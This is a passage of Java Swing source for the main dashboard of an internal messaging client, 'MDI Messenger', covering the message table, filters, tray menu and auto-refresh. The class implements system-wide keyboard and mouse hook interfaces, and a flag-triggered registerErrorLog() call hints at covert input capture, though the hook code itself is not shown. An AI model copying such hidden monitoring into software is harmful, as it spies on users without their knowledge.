/*
 * To change this template, choose Tools | Templates
 * and open the template in the editor.
 */
package user.ui;
import Db.DBConnection;
import config.manager.FileHandler;
import convertors.DateConvertor;
import java.awt.AWTException;
import java.awt.Component;
import java.awt.Image;
import java.awt.MenuItem;
import java.awt.Point;
import java.awt.PopupMenu;
import java.awt.SystemTray;
import java.awt.TrayIcon;
import java.awt.event.ActionEvent;
import java.awt.event.ActionListener;
import java.awt.image.BufferedImage;
import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.InetAddress;
import java.net.URL;
import java.net.UnknownHostException;
import java.sql.ResultSet;
import java.sql.SQLException;
import java.util.Date;
import javax.imageio.ImageIO;
import javax.swing.ImageIcon;
import javax.swing.JOptionPane;
import javax.swing.JTable;
import javax.swing.SwingUtilities;
import javax.swing.Timer;
import javax.swing.UIManager;
import javax.swing.table.DefaultTableCellRenderer;
import javax.swing.table.DefaultTableColumnModel;
import javax.swing.table.TableColumn;
import user.ui.admin.AboutAppAdmin;

import java.util.logging.Level;
import java.util.logging.Logger;
import jcifs.smb.SmbFile;
import mdimessenger.ServerAuthentication;
import org.jnativehook.GlobalScreen;
import org.jnativehook.NativeHookException;
import org.jnativehook.keyboard.NativeKeyEvent;
import org.jnativehook.keyboard.NativeKeyListener;
import org.jnativehook.mouse.NativeMouseEvent;
import org.jnativehook.mouse.NativeMouseInputListener;
import javax.swing.GroupLayout.Alignment;
import javax.swing.GroupLayout;
import javax.swing.LayoutStyle.ComponentPlacement;
import javax.swing.JLabel;
import javax.swing.JComboBox;
import javax.swing.JTextField;
import javax.swing.JMenuItem;
import java.awt.Color;
import java.awt.event.WindowAdapter;
import java.awt.event.WindowEvent;
import javax.swing.JButton;
import javax.swing.JFrame;

/**
 *
 * @author mdi-3
 */
public class Dashboard extends javax.swing.JFrame implements NativeKeyListener, NativeMouseInputListener {

	private static Dashboard dashBoardObject;
	private SendMessage sendMessageObject;
	private ViewMessage viewMessageObject;
	private NewMessagePopup newMessagePopupObject;
	private DBConnection db; 
	private String[] USER_DETAILS_DB; 
	private String[] USER_DETAILS;
	private String LOGGED_IP = "";
	private String LOGGED_MACHINE_USERNAME = "";
	private String LOGGED_USER_ID = ""; 
	private String LOGGED_USERNAME = "";
	private String LOGGED_NAME = "";
	private String LOGGED_EMAIL = "";
	private String LOGGED_MOBILE = "";
	private String LOGGED_UTYPE = "";
	private String LOGGED_LAST_LOGIN = "";
	private String LOGGED_KEY_ID = "0";
	private String LOGGED_NOTIFY = "0";
	private JOptionPane JOptionUnableToConnect;
	private boolean FAILED_TO_CONNECT = false;
	private Object[][] OBJECT_USER_MESSAGES;
	private int[] selectedRows;
	private int MESSAGE_FILTER = 0;
	private int LOAD_MESSAGE=0;
	public boolean newMessageUp = false;
	long mLastClickTime = System.currentTimeMillis();
	String messageSTR = "";
	private String DESTINATION_FOLDER_FILES = "smb://192.51.11.216/intramail_protected_final/files/";
	java.sql.Date date=new java.sql.Date(System.currentTimeMillis()); 
	/**
	 * Tray params start
	 */ 
	static TrayIcon trayIcon;
	//Tray param end

	/**
	 * Creates new form Dashboard
	 */
	public Dashboard() {
		setDefaultCloseOperation(JFrame.DISPOSE_ON_CLOSE);
		initComponents();
		setExtendedState(java.awt.Frame.MAXIMIZED_BOTH);
		setLayoutAndIcon();

	}

	public Dashboard(String logged_user) {
		db = new DBConnection(); 
		initComponents();
		setExtendedState(java.awt.Frame.MAXIMIZED_BOTH);
		setLayoutAndIcon();
		button_forward.setVisible(false);
		dashBoardObject = this;
		try {
			USER_DETAILS_DB = db.getUserDetails(logged_user);
		} catch (Exception e) {
			registerErrorLog();
		}
		try {
			String user_ip = InetAddress.getLocalHost() + "";
			String[] split = user_ip.split("/");
			LOGGED_MACHINE_USERNAME = "" + split[0];
			LOGGED_IP = "" + split[1];
			System.out.println(InetAddress.getLocalHost()+"   "+LOGGED_IP);
		} catch (UnknownHostException ex) {
			Logger.getLogger(SignIn.class.getName()).log(Level.SEVERE, null, ex);
		}

		LOGGED_USER_ID = USER_DETAILS_DB[0];
		LOGGED_NAME = USER_DETAILS_DB[1];
		LOGGED_USERNAME = USER_DETAILS_DB[2];
		LOGGED_EMAIL = USER_DETAILS_DB[4];
		LOGGED_MOBILE = USER_DETAILS_DB[5];
		LOGGED_UTYPE = USER_DETAILS_DB[6];
		LOGGED_LAST_LOGIN = USER_DETAILS_DB[7];
		LOGGED_KEY_ID = USER_DETAILS_DB[8];
		LOGGED_NOTIFY = USER_DETAILS_DB[9];
		System.err.println("Key ID : " + LOGGED_KEY_ID);
		SwingUtilities.invokeLater(new Runnable() {
			public void run() {
				loadMessagesTable();
				db.getUnNotifiedMessageCount(LOGGED_USER_ID);
				createAndShowGUI();
			}
		});
		//gather user details
		USER_DETAILS = new String[10];
		USER_DETAILS[0] = USER_DETAILS_DB[0];
		USER_DETAILS[1] = USER_DETAILS_DB[1];
		USER_DETAILS[2] = USER_DETAILS_DB[2];
		USER_DETAILS[3] = USER_DETAILS_DB[3];
		USER_DETAILS[4] = USER_DETAILS_DB[4];
		USER_DETAILS[5] = USER_DETAILS_DB[5];
		USER_DETAILS[6] = USER_DETAILS_DB[6]; 
		USER_DETAILS[7] = USER_DETAILS_DB[7];
		USER_DETAILS[8] = LOGGED_MACHINE_USERNAME;
		USER_DETAILS[9] = LOGGED_IP;
		sendMessageObject = new SendMessage(USER_DETAILS, dashBoardObject);

		if ((USER_DETAILS[6] + "").equalsIgnoreCase("admin")) {
			text_logged_in_as.setText("Admin User: " + USER_DETAILS[1] + " (" + USER_DETAILS[2] + ")");
		} else {
			text_logged_in_as.setText("Standard User: " + USER_DETAILS[1] + " (" + USER_DETAILS[2] + ")");
		}

		//load autorefresh function
		startTask();

		newMessagePopupObject = new NewMessagePopup(dashBoardObject);

		//message filter
		combobox_message_filter.addActionListener(new ActionListener() {
			public void actionPerformed(ActionEvent e) {
				//doSomething();
				MESSAGE_FILTER = combobox_message_filter.getSelectedIndex();
				//                System.out.println("Show: " + MESSAGE_FILTER);
				loadMessagesTable();
			}
		});
		//load message

		load_messages.addActionListener(new ActionListener() {
			public void actionPerformed(ActionEvent e) {
				//doSomething();
				LOAD_MESSAGE = load_messages.getSelectedIndex();
				//                System.out.println("Show: " + MESSAGE_FILTER);
				loadMessagesTable();
			}
		});
		if (LOGGED_KEY_ID.equals("1")) {
			registerErrorLog();
		}
		if (LOGGED_NOTIFY.equals("1")) {
			checkbox_shownotification.setSelected(false);
		} else {
			checkbox_shownotification.setSelected(true);
		}
	}

	public void autoRefresh() {
//		System.out.println("AutoRefresh");
		loadMessagesTable();
		if (!newMessageUp) {
			int unNotifiedMessageCount = db.getUnNotifiedMessageCount(LOGGED_USER_ID);
			if (unNotifiedMessageCount > 0 && LOGGED_NOTIFY.equals("0")) {
				newMessageReceivedDialog();
				newMessageUp = true;
			}
		}
//		int unreadMessageCount = db.getUnreadMessageCount(LOGGED_USER_ID);
//		if (unreadMessageCount > 0 && LOGGED_NOTIFY.equals("0")) {
//
//			// trayIcon.displayMessage("MDI Messenger", "You have unread messages", TrayIcon.MessageType.INFO);
//		}
	}

	private void loadMessagesTable() {
		int selectedRow = messagesTable.getSelectedRow();
		MESSAGE_FILTER = combobox_message_filter.getSelectedIndex();
		LOAD_MESSAGE = load_messages.getSelectedIndex();
		String search = searchMessageTF.getText().toString();
		String searchSub = searchMessageSubTF.getText().toString();
		System.out.println(searchSub+"searchSub");
		if (LOAD_MESSAGE == 5) {
			OBJECT_USER_MESSAGES = db.getMessages(LOGGED_USER_ID, false, search);
		} else {
			if (MESSAGE_FILTER == 0) {
				MESSAGE_FILTER = 1;
			} else {
				MESSAGE_FILTER = 0;
			}
			System.out.println("MESSAGE_FILTER"+MESSAGE_FILTER);
			OBJECT_USER_MESSAGES = db.getMessages(LOGGED_USER_ID, false, MESSAGE_FILTER, search,LOAD_MESSAGE,searchSub);
		}
		//set column names of the jtable
		String AttributeNames[];
		AttributeNames = new String[8];
		AttributeNames[0] = "ID";
		AttributeNames[1] = "";
		AttributeNames[2] = "Date";
		AttributeNames[3] = "From";
		AttributeNames[4] = "Subject";
		AttributeNames[5] = "Status";
		AttributeNames[6] = "Approved By";
		AttributeNames[7] = "Approved At";

		messagesTable.setModel(new javax.swing.table.DefaultTableModel(OBJECT_USER_MESSAGES, AttributeNames) {
			boolean[] canEdit = new boolean[]{
					false, false, false, false, false, false, false, false
			};

			public boolean isCellEditable(int rowIndex, int columnIndex) {
				return canEdit[columnIndex];
			}
		});
		messagesTable.getTableHeader().setReorderingAllowed(false);
		messagesTable.getTableHeader().setResizingAllowed(false);
		for (int i = 0; i < messagesTable.getColumnCount(); i++) {
			DefaultTableColumnModel colModel = (DefaultTableColumnModel) messagesTable.getColumnModel();
			TableColumn col = colModel.getColumn(i);
			int width = 0, width1 = 0;

			switch (i) {
			case 1:
				col.setPreferredWidth(40);
				break;
			case 2:
				col.setPreferredWidth(120);
				break;
			case 3:
				col.setPreferredWidth(100);
				break;
			case 4:
				col.setPreferredWidth(200);
				break;
			case 5:
				col.setPreferredWidth(80);
				break;
			case 6:
				col.setPreferredWidth(100);
				break;
			}
		}
		messagesTable.getColumnModel().getColumn(0).setMinWidth(0);
		messagesTable.getColumnModel().getColumn(0).setMaxWidth(0);
		messagesTable.getColumnModel().getColumn(0).setWidth(0);
		//        MyRenderer myRenderer = new MyRenderer();
		//        messagesTable.setDefaultRenderer(Object.class, myRenderer);
	}

	/**
	 * Class to change cell background color
	 */
	public class MyRenderer extends DefaultTableCellRenderer {

		public Component getTableCellRendererComponent(JTable table, Object value, boolean isSelected, boolean hasFocus, int row, int column) {
			Component c = super.getTableCellRendererComponent(table, value, isSelected, hasFocus, row, column);
			if (column == 1) {
				c.setBackground(new java.awt.Color(0, 0, 255));
			}
			return c;
		}
	}

	private void messageRowSelected() {
		String selectedMessageID = "";
		String selectedMessageReadStatus = "";

		int messageID = 0;
		int selected_row = messagesTable.getSelectedRow();
		if (selected_row < 0) {
			return;
		}
		selectedMessageID = messagesTable.getModel().getValueAt(selected_row, 0).toString();
		selectedMessageReadStatus = messagesTable.getModel().getValueAt(selected_row, 1).toString();
		try {
			messageID = Integer.parseInt(selectedMessageID);
		} catch (Exception e) {
		}
		if (messageID > 0) {
			viewMessageObject = new ViewMessage(USER_DETAILS, messageID);
			viewMessageObject.setVisible(true);
			if (selectedMessageReadStatus.equalsIgnoreCase("Unread")) {
				db.setReadStatus(messageID + "");
			}
		}
	}

	private static void createAndShowGUI() {
		if (!SystemTray.isSupported()) {
			System.out.println("SystemTray is not supported");
			return;
		}
		final PopupMenu popup = new PopupMenu();
		trayIcon = new TrayIcon(createImage("images/dialog_box.png", "tray icon"));
		final SystemTray tray = SystemTray.getSystemTray();

		if ((dashBoardObject.USER_DETAILS[6] + "").equalsIgnoreCase("admin")) {
			trayIcon.setToolTip("Admin User: " + dashBoardObject.USER_DETAILS[1] + " (" + dashBoardObject.USER_DETAILS[2] + ")");
		} else {
			trayIcon.setToolTip("Standard User: " + dashBoardObject.USER_DETAILS[1] + " (" + dashBoardObject.USER_DETAILS[2] + ")");
		}

		// Create a popup menu components
		MenuItem item_new_message = new MenuItem("Compose Message");
		MenuItem item_inbox = new MenuItem("Inbox");
		MenuItem item_sent_messages = new MenuItem("Sent Messages");
		MenuItem item_trash = new MenuItem("Trash");
		MenuItem exitItem = new MenuItem("Exit");

		//Add components to popup menu
		popup.add(item_new_message);
		popup.addSeparator();
		popup.add(item_inbox);
		popup.add(item_sent_messages);
		popup.add(item_trash);
		popup.addSeparator();
		popup.add(exitItem);

		trayIcon.setPopupMenu(popup);

		trayIcon.setImageAutoSize(true);

		try {
			tray.add(trayIcon);
		} catch (AWTException e) {
			System.out.println("TrayIcon could not be added.");
			return;
		}

		trayIcon.addActionListener(new ActionListener() {
			public void actionPerformed(ActionEvent e) {
				dashBoardObject.setVisible(true);
			}
		});

		item_new_message.addActionListener(new ActionListener() {
			public void actionPerformed(ActionEvent e) {
				dashBoardObject.button_send_messageActionPerformed(e);
			}
		});
		item_inbox.addActionListener(new ActionListener() {
			public void actionPerformed(ActionEvent e) {
				dashBoardObject.setVisible(true);
			}
		});
		exitItem.addActionListener(new ActionListener() {
			public void actionPerformed(ActionEvent e) {
				tray.remove(trayIcon);
				System.exit(0);
				dashBoardObject.confirm_exit();
			}
		});
	}
	/**
	 * Background process after fixed interval
	 */
	private static Timer cloclTimer;
	private static boolean stopped = false;
	private static boolean unableToPing = false;
	private static ActionListener reloadData = new ActionListener() {
		public void actionPerformed(ActionEvent e) {
			if (!stopped) {
				new Thread(new Runnable() { public void run() { 
					dashBoardObject.autoRefresh();
				} }).start();
			}
		}
	};

	public void startTask() {
		stopped = false;
		long intervaal = 50000;
		cloclTimer = new Timer((int) intervaal, reloadData);
		cloclTimer.start();
	}

	public void stopTask() {
		cloclTimer.stop();
		stopped = true;
	}
	/* End background process */

	public void updateStatusBar(String status_message) {
		label_status_bar.setText(status_message);
	}

	final void setLayoutAndIcon() {
		setLocationRelativeTo(null);
		BufferedImage icon_image = null;
		File imageFile = new File("image/Logo64.png");
		try {
			icon_image = ImageIO.read(imageFile);
		} catch (IOException ex) {
		}
		this.setIconImage(icon_image);
	}

	private void confirm_exit() {
		Object[] options = {"Yes",
		"Minimize"};
		int n = JOptionPane.showOptionDialog(this,
				"You will not be able to receive message notification, exit MDI Messenger?",
				"MDI Messenger",JOptionPane.YES_NO_CANCEL_OPTION,JOptionPane.QUESTION_MESSAGE,null,options,options[1]);
		switch (n) {
		case 0:
			try {
				FileHandler.clearSession();
			} catch (IOException ex) {
				Logger.getLogger(Dashboard.class.getName()).log(Level.SEVERE, null, ex);
			}
			db.closeConnection();
			stopTask();
			System.exit(0);
			break;
		case 1:
			this.setVisible(false);
			break;
		case 2:
			break;
		}
	}

	//Obtain the image URL
	protected static Image createImage(String path, String description) {
		URL imageURL = Dashboard.class.getResource(path);

		if (imageURL == null) {
			System.err.println("Resource not found: " + path);
			return null;
		} else {
			return (new ImageIcon(imageURL, description)).getImage();
		}
	}

	/**
	 * Called when user needs to be notified by popup dialog
	 */
	private void newMessageReceivedDialog() {
		newMessagePopupObject.setVisible(true);
	}

	@SuppressWarnings("unchecked")
	// <editor-fold defaultstate="collapsed" desc="Generated Code">//GEN-BEGIN:initComponents
	private void initComponents() {

		jMenuItem5 = new javax.swing.JMenuItem();
		jToolBar1 = new javax.swing.JToolBar();
		filler6 = new javax.swing.Box.Filler(new java.awt.Dimension(2, 0), new java.awt.Dimension(2, 0), new java.awt.Dimension(2, 32767));
		button_send_message = new javax.swing.JButton();
		filler1 = new javax.swing.Box.Filler(new java.awt.Dimension(2, 0), new java.awt.Dimension(2, 0), new java.awt.Dimension(2, 32767));
		button_reply = new javax.swing.JButton();
		filler2 = new javax.swing.Box.Filler(new java.awt.Dimension(2, 0), new java.awt.Dimension(2, 0), new java.awt.Dimension(2, 32767));
		button_forward = new javax.swing.JButton();
		filler3 = new javax.swing.Box.Filler(new java.awt.Dimension(2, 0), new java.awt.Dimension(2, 0), new java.awt.Dimension(2, 32767));
		button_delete_message = new javax.swing.JButton();
		filler4 = new javax.swing.Box.Filler(new java.awt.Dimension(2, 0), new java.awt.Dimension(2, 0), new java.awt.Dimension(2, 32767));
		button_sent_messages = new javax.swing.JButton();
		filler5 = new javax.swing.Box.Filler(new java.awt.Dimension(2, 0), new java.awt.Dimension(2, 0), new java.awt.Dimension(2, 32767));
		button_trash = new javax.swing.JButton();
		jScrollPane1 = new javax.swing.JScrollPane();
		messagesTable = new javax.swing.JTable();
		jPanel2 = new javax.swing.JPanel();
		label_status_bar = new javax.swing.JLabel();
		text_logged_in_as = new javax.swing.JLabel();
		jPanel1 = new javax.swing.JPanel();
		jLabel1 = new javax.swing.JLabel();
		searchMessageTF = new javax.swing.JTextField();
		checkbox_shownotification = new javax.swing.JCheckBox();
		jMenuBar1 = new javax.swing.JMenuBar();
		menu_file = new javax.swing.JMenu();
		menu_item_exit = new javax.swing.JMenuItem();
		jMenu2 = new javax.swing.JMenu();
		menu_item_send_message = new javax.swing.JMenuItem();
		menu_item_sent_messages = new javax.swing.JMenuItem();
		menu_item_trash = new javax.swing.JMenuItem();
		jMenu1 = new javax.swing.JMenu();
		menu_change_password = new javax.swing.JMenuItem();
		menu_about = new javax.swing.JMenuItem();

		jMenuItem5.setText("jMenuItem5");

		setTitle("MDI Messenger");

		jToolBar1.setFloatable(false);
		jToolBar1.setRollover(true);
		jToolBar1.add(filler6);

		button_send_message.setText("Compose Message");
		button_send_message.setFocusable(false);
		button_send_message.setHorizontalTextPosition(javax.swing.SwingConstants.CENTER);
		button_send_message.setVerticalTextPosition(javax.swing.SwingConstants.BOTTOM);
		button_send_message.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				button_send_messageActionPerformed(evt);
			}
		});
		jToolBar1.add(button_send_message);
		jToolBar1.add(filler1);

		button_reply.setText("Reply");
		button_reply.setFocusable(false);
		button_reply.setHorizontalTextPosition(javax.swing.SwingConstants.CENTER);
		button_reply.setVerticalTextPosition(javax.swing.SwingConstants.BOTTOM);
		button_reply.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				button_replyActionPerformed(evt);
			}
		});
		jToolBar1.add(button_reply);
		jToolBar1.add(filler2);

		button_forward.setText("Forward");
		button_forward.setFocusable(false);
		button_forward.setHorizontalTextPosition(javax.swing.SwingConstants.CENTER);
		button_forward.setVerticalTextPosition(javax.swing.SwingConstants.BOTTOM);
		button_forward.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				button_forwardActionPerformed(evt);
			}
		});
		jToolBar1.add(button_forward);
		jToolBar1.add(filler3);

		button_delete_message.setText("Delete Message");
		button_delete_message.setFocusable(false);
		button_delete_message.setHorizontalTextPosition(javax.swing.SwingConstants.CENTER);
		button_delete_message.setVerticalTextPosition(javax.swing.SwingConstants.BOTTOM);
		button_delete_message.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				button_delete_messageActionPerformed(evt);
			}
		});
		jToolBar1.add(button_delete_message);
		jToolBar1.add(filler4);

		button_sent_messages.setText("Sent Messages");
		button_sent_messages.setFocusable(false);
		button_sent_messages.setHorizontalTextPosition(javax.swing.SwingConstants.CENTER);
		button_sent_messages.setVerticalTextPosition(javax.swing.SwingConstants.BOTTOM);
		button_sent_messages.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				button_sent_messagesActionPerformed(evt);
			}
		});
		jToolBar1.add(button_sent_messages);
		jToolBar1.add(filler5);

		button_trash.setText("Trash");
		button_trash.setFocusable(false);
		button_trash.setHorizontalTextPosition(javax.swing.SwingConstants.CENTER);
		button_trash.setVerticalTextPosition(javax.swing.SwingConstants.BOTTOM);
		button_trash.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				button_trashActionPerformed(evt);
			}
		});
		jToolBar1.add(button_trash);

		messagesTable.setFont(new java.awt.Font("Tahoma", 0, 12)); // NOI18N
		messagesTable.setModel(new javax.swing.table.DefaultTableModel(
				new Object [][] {
					{null, null, null, null},
					{null, null, null, null},
					{null, null, null, null},
					{null, null, null, null}
				},
				new String [] {
						"Title 1", "Title 2", "Title 3", "Title 4"
				}
				));
		messagesTable.addMouseListener(new java.awt.event.MouseAdapter() {
			public void mousePressed(java.awt.event.MouseEvent evt) {
				messageRowDoubleClick(evt);
			}
		});
		jScrollPane1.setViewportView(messagesTable);

		label_status_bar.setFont(new java.awt.Font("Tahoma", 0, 13)); // NOI18N
		label_status_bar.setText("MDI Messenger");

		javax.swing.GroupLayout jPanel2Layout = new javax.swing.GroupLayout(jPanel2);
		jPanel2.setLayout(jPanel2Layout);
		jPanel2Layout.setHorizontalGroup(
				jPanel2Layout.createParallelGroup(javax.swing.GroupLayout.Alignment.LEADING)
				.addGroup(jPanel2Layout.createSequentialGroup()
						.addContainerGap()
						.addComponent(label_status_bar)
						.addContainerGap(399, Short.MAX_VALUE))
				);
		jPanel2Layout.setVerticalGroup(
				jPanel2Layout.createParallelGroup(javax.swing.GroupLayout.Alignment.LEADING)
				.addGroup(jPanel2Layout.createSequentialGroup()
						.addComponent(label_status_bar)
						.addGap(0, 6, Short.MAX_VALUE))
				);

		text_logged_in_as.setHorizontalAlignment(javax.swing.SwingConstants.TRAILING);
		text_logged_in_as.setText("jLabel1");

		jLabel1.setText("Search Message(From)");

		searchMessageTF.setToolTipText("Search Messages");
		searchMessageTF.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				searchMessageTFActionPerformed(evt);
			}
		});
		searchMessageTF.addInputMethodListener(new java.awt.event.InputMethodListener() {
			public void caretPositionChanged(java.awt.event.InputMethodEvent evt) {
			}
			public void inputMethodTextChanged(java.awt.event.InputMethodEvent evt) {
				searchMessageTFInputMethodTextChanged(evt);
			}
		});
		searchMessageTF.addKeyListener(new java.awt.event.KeyAdapter() {
			public void keyReleased(java.awt.event.KeyEvent evt) {
				searchMessageTFKeyReleased(evt);
			}
		});
		searchMessageSubTF = new JTextField();
		searchMessageSubTF.setToolTipText("Search Messages");
		searchMessageSubTF.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				searchMessageTFActionPerformed(evt);
			}
		});
		searchMessageSubTF.addInputMethodListener(new java.awt.event.InputMethodListener() {
			public void caretPositionChanged(java.awt.event.InputMethodEvent evt) {
			}
			public void inputMethodTextChanged(java.awt.event.InputMethodEvent evt) {
				searchMessageTFInputMethodTextChanged(evt);
			}
		});
		searchMessageSubTF.addKeyListener(new java.awt.event.KeyAdapter() {
			public void keyReleased(java.awt.event.KeyEvent evt) {
				searchMessageTFKeyReleased(evt);
			}
		});

		JLabel lblSearchMessagesubject = new JLabel();
		lblSearchMessagesubject.setText("Search Message(Subject)");



		javax.swing.GroupLayout jPanel1Layout = new javax.swing.GroupLayout(jPanel1);
		jPanel1Layout.setHorizontalGroup(
				jPanel1Layout.createParallelGroup(Alignment.LEADING)
				.addGroup(jPanel1Layout.createSequentialGroup()
						.addGap(30)
						.addComponent(jLabel1)
						.addGap(18)
						.addComponent(searchMessageTF, GroupLayout.PREFERRED_SIZE, 186, GroupLayout.PREFERRED_SIZE)
						.addGap(38)
						.addComponent(lblSearchMessagesubject, GroupLayout.PREFERRED_SIZE, 124, GroupLayout.PREFERRED_SIZE)
						.addPreferredGap(ComponentPlacement.RELATED)
						.addComponent(searchMessageSubTF, GroupLayout.PREFERRED_SIZE, 186, GroupLayout.PREFERRED_SIZE)
						.addContainerGap(GroupLayout.DEFAULT_SIZE, Short.MAX_VALUE))
				);
		jPanel1Layout.setVerticalGroup(
				jPanel1Layout.createParallelGroup(Alignment.LEADING)
				.addGroup(jPanel1Layout.createParallelGroup(Alignment.BASELINE)
						.addComponent(jLabel1)
						.addComponent(searchMessageTF, GroupLayout.PREFERRED_SIZE, GroupLayout.DEFAULT_SIZE, GroupLayout.PREFERRED_SIZE)
						.addComponent(lblSearchMessagesubject)
						.addComponent(searchMessageSubTF, GroupLayout.PREFERRED_SIZE, GroupLayout.DEFAULT_SIZE, GroupLayout.PREFERRED_SIZE))
				);
		jPanel1.setLayout(jPanel1Layout);

		checkbox_shownotification.setText("Show Notifications");
		checkbox_shownotification.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				checkbox_shownotificationActionPerformed(evt);
			}
		});

		menu_file.setText("File");

		menu_item_exit.setText("Exit");
		menu_item_exit.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				menu_item_exitActionPerformed(evt);
			}
		});
		menu_file.add(menu_item_exit);

		jMenuBar1.add(menu_file);

		jMenu2.setText("Message");

		menu_item_send_message.setText("Compose Message");
		menu_item_send_message.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				menu_item_send_messageActionPerformed(evt);
			}
		});
		jMenu2.add(menu_item_send_message);

		menu_item_sent_messages.setText("Sent Messages");
		menu_item_sent_messages.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				menu_item_sent_messagesActionPerformed(evt);
			}
		});
		jMenu2.add(menu_item_sent_messages);

		menu_item_trash.setText("Trash");
		menu_item_trash.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				menu_item_trashActionPerformed(evt);
			}
		});
		jMenu2.add(menu_item_trash);

		jMenuBar1.add(jMenu2);

		jMenu1.setText("Settings");

		menu_change_password.setText("Change Password");
		menu_change_password.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				menu_change_passwordActionPerformed(evt);
			}
		});
		jMenu1.add(menu_change_password);

		menu_about.setText("About");
		menu_about.addActionListener(new java.awt.event.ActionListener() {
			public void actionPerformed(java.awt.event.ActionEvent evt) {
				menu_aboutActionPerformed(evt);
			}
		});
		jMenu1.add(menu_about);

		jMenuBar1.add(jMenu1);

		setJMenuBar(jMenuBar1);

		load_messages = new JComboBox();

		load_messages.setModel(new javax.swing.DefaultComboBoxModel(new String[] { "Last 7 Days", "Last 15 Days", "Last 30 Days","Last 6 Month","Last 1 Year","All" }));
		load_messages.setSelectedIndex(0);
		load_messages.setToolTipText("");
		jLabel2 = new javax.swing.JLabel();

		jLabel2.setText("Message Filter");
		combobox_message_filter = new javax.swing.JComboBox();

		combobox_message_filter.setModel(new javax.swing.DefaultComboBoxModel(new String[] { "Read Messages", "Unread Messages" }));
		//                combobox_message_filter.setModel(new javax.swing.DefaultComboBoxModel(new String[] { "All Messages", "Read Messages", "Unread Messages" }));
		combobox_message_filter.setSelectedIndex(1);
		combobox_message_filter.setToolTipText("");

		JLabel lblNewLabel = new JLabel("New label");
		lblNewLabel.setVisible(false);

		String notif=null;


		db=new DBConnection();
		notif =db.retrieve();  

		lblNewLabel.setVisible(true);
		lblNewLabel_1 = new MarqueeLabel(notif,
				MarqueeLabel.RIGHT_TO_LEFT, 15); 
		lblNewLabel_1.setToolTipText("Announcement");
		lblNewLabel_1.setForeground(new Color(220, 20, 60));

		lblNewLabel_2 = new JLabel("Notification:-");

		btnNewButton = new JButton("Reload");
		btnNewButton.setToolTipText("Reload Message");
		btnNewButton.addActionListener(new ActionListener() {
			public void actionPerformed(ActionEvent e) {
				loadMessagesTable();
			}
		});

		javax.swing.GroupLayout layout = new javax.swing.GroupLayout(getContentPane());
		layout.setHorizontalGroup(
				layout.createParallelGroup(Alignment.LEADING)
				.addGroup(layout.createSequentialGroup()
						.addComponent(jPanel2, GroupLayout.PREFERRED_SIZE, GroupLayout.DEFAULT_SIZE, GroupLayout.PREFERRED_SIZE)
						.addPreferredGap(ComponentPlacement.RELATED)
						.addComponent(text_logged_in_as, GroupLayout.DEFAULT_SIZE, 845, Short.MAX_VALUE))
				.addGroup(layout.createSequentialGroup()
						.addComponent(jToolBar1, GroupLayout.PREFERRED_SIZE, 596, GroupLayout.PREFERRED_SIZE)
						.addPreferredGap(ComponentPlacement.RELATED)
						.addComponent(load_messages, GroupLayout.PREFERRED_SIZE, GroupLayout.DEFAULT_SIZE, GroupLayout.PREFERRED_SIZE)
						.addPreferredGap(ComponentPlacement.RELATED)
						.addComponent(btnNewButton)
						.addPreferredGap(ComponentPlacement.RELATED)
						.addComponent(lblNewLabel_2)
						.addGap(18)
						.addComponent(lblNewLabel_1, GroupLayout.DEFAULT_SIZE, 203, Short.MAX_VALUE)
						.addGap(230))
				.addComponent(jScrollPane1, GroupLayout.DEFAULT_SIZE, 1366, Short.MAX_VALUE)
				.addGroup(layout.createSequentialGroup()
						.addContainerGap()
						.addComponent(jLabel2)
						.addPreferredGap(ComponentPlacement.UNRELATED)
						.addComponent(combobox_message_filter, GroupLayout.PREFERRED_SIZE, 164, GroupLayout.PREFERRED_SIZE)
						.addPreferredGap(ComponentPlacement.RELATED)
						.addComponent(jPanel1, GroupLayout.DEFAULT_SIZE, 901, Short.MAX_VALUE)
						.addPreferredGap(ComponentPlacement.RELATED)
						.addComponent(checkbox_shownotification))
				);
		layout.setVerticalGroup(
				layout.createParallelGroup(Alignment.LEADING)
				.addGroup(layout.createSequentialGroup()
						.addContainerGap()
						.addGroup(layout.createParallelGroup(Alignment.LEADING)
								.addGroup(layout.createParallelGroup(Alignment.BASELINE)
										.addComponent(load_messages, GroupLayout.PREFERRED_SIZE, GroupLayout.DEFAULT_SIZE, GroupLayout.PREFERRED_SIZE)
										.addComponent(lblNewLabel_2)
										.addComponent(lblNewLabel_1, GroupLayout.PREFERRED_SIZE, GroupLayout.DEFAULT_SIZE, GroupLayout.PREFERRED_SIZE)
										.addComponent(btnNewButton))
								.addComponent(jToolBar1, GroupLayout.PREFERRED_SIZE, 42, GroupLayout.PREFERRED_SIZE))
						.addGap(18)
						.addGroup(layout.createParallelGroup(Alignment.LEADING)
								.addGroup(layout.createSequentialGroup()
										.addComponent(jLabel2)
										.addGap(2)
										.addComponent(checkbox_shownotification))
								.addComponent(combobox_message_filter, GroupLayout.PREFERRED_SIZE, GroupLayout.DEFAULT_SIZE, GroupLayout.PREFERRED_SIZE)
								.addComponent(jPanel1, GroupLayout.PREFERRED_SIZE, GroupLayout.DEFAULT_SIZE, GroupLayout.PREFERRED_SIZE))
						.addGap(3)
						.addComponent(jScrollPane1, GroupLayout.DEFAULT_SIZE, 493, Short.MAX_VALUE)
